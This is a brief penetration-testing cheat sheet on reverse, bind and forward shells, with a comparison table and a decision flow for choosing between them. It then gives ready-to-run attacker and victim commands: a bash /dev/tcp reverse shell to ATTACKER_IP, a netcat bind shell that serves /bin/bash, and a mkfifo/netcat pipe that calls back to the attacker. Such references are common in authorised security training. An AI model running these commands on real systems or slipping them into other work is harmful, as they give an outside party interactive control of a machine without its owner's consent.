# Shell Types — Quick Reference

| Type | How It Works | When to Use |
|---|---|---|
| **Reverse Shell** | Victim connects back to attacker | Most common, works through restrictive firewalls |
| **Bind Shell** | Victim listens, attacker connects | Internal networks without outbound restrictions |
| **Forward Shell** | FIFO pipe bridges shell and socket | When both reverse and bind are blocked |

---

## Decision Flow

```
Can the victim reach you outbound?
  YES → Reverse Shell

Can you reach the victim inbound?
  YES → Bind Shell

Both blocked?
  → Forward Shell (FIFO)
```

---

## Quick Commands

**Reverse (attacker listens):**
```bash
# Attacker
rlwrap nc -nlvp 4444

# Victim
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

**Bind (victim listens):**
```bash
# Victim
nc -nlvp 4646 -e /bin/bash

# Attacker
nc VICTIM_IP 4646
```

**Forward (FIFO):**
```bash
# Victim
mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc ATTACKER_IP 4444 > /tmp/f

# Attacker
nc -nlvp 4444
```
